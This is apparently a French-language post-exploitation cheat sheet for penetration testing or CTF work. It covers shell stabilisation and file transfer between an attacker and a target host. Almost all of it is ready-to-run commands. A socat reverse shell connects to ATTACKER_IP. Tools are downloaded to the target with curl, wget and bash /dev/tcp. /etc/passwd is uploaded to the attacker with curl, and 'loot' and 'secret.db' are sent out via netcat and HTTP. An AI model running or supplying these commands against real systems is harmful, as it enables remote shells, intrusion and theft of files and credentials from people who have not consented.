# TTY Stabilization & File Transfers

## 1. Stabilisation de Shell (TTY)

### Méthode Python (la plus courante)
```bash
# 1. Sur la cible : spawner un pty bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# (ou python / script : script -qc /bin/bash /dev/null)

# 2. Mettre en pause avec Ctrl+Z, puis sur votre machine :
stty raw -echo; fg

# 3. Taper Entrée deux fois, puis configurer le terminal :
export TERM=xterm-256color
export SHELL=/bin/bash
stty rows 40 columns 160   # adapter avec la sortie de `stty size` en local
```

### Méthode Socat (TTY complet direct)
```bash
# Attaquant :
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Cible :
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

---

## 2. Transfert de fichiers : Attaquant -> Cible

### Serveur HTTP Python
```bash
# Attaquant (dans le dossier contenant les fichiers) :
python3 -m http.server 8000
```
```bash
# Cible :
curl http://ATTACKER_IP:8000/outil -o /tmp/outil
wget http://ATTACKER_IP:8000/outil -O /tmp/outil
# Sans curl ni wget (bash /dev/tcp) :
exec 3<>/dev/tcp/ATTACKER_IP/8000 && echo -e "GET /outil HTTP/1.0\r\n\r\n" >&3 && cat <&3 > /tmp/outil
```

### Netcat (`nc`)
```bash
# Cible (écoute et écrit) :
nc -lnvp 4444 > /tmp/outil
# Attaquant (envoie) :
nc -w 3 TARGET_IP 4444 < outil
```

### Base64 Copy-Paste (zéro réseau requis)
```bash
# Attaquant :
base64 -w 0 outil; echo
# Cible :
echo "BASE64_ICI" | base64 -d > /tmp/outil && chmod +x /tmp/outil
```

---

## 3. Transfert de fichiers : Cible -> Attaquant

### Serveur HTTP Upload rapide (Python)
```bash
# Attaquant (réception via PUT ou POST) :
python3 -m pip install uploadserver
python3 -m uploadserver 8000
# Cible :
curl -F 'files=@/etc/passwd' http://ATTACKER_IP:8000/upload
```

### Netcat (`nc`)
```bash
# Attaquant (écoute) :
nc -lnvp 4444 > loot.tar.gz
# Cible (envoie) :
nc -w 3 ATTACKER_IP 4444 < loot.tar.gz
```

### Exfiltration HTTP simple via Python (si `python3` sur la cible)
```bash
# Cible :
python3 -m http.server 8888
# Attaquant :
wget http://TARGET_IP:8888/secret.db
```
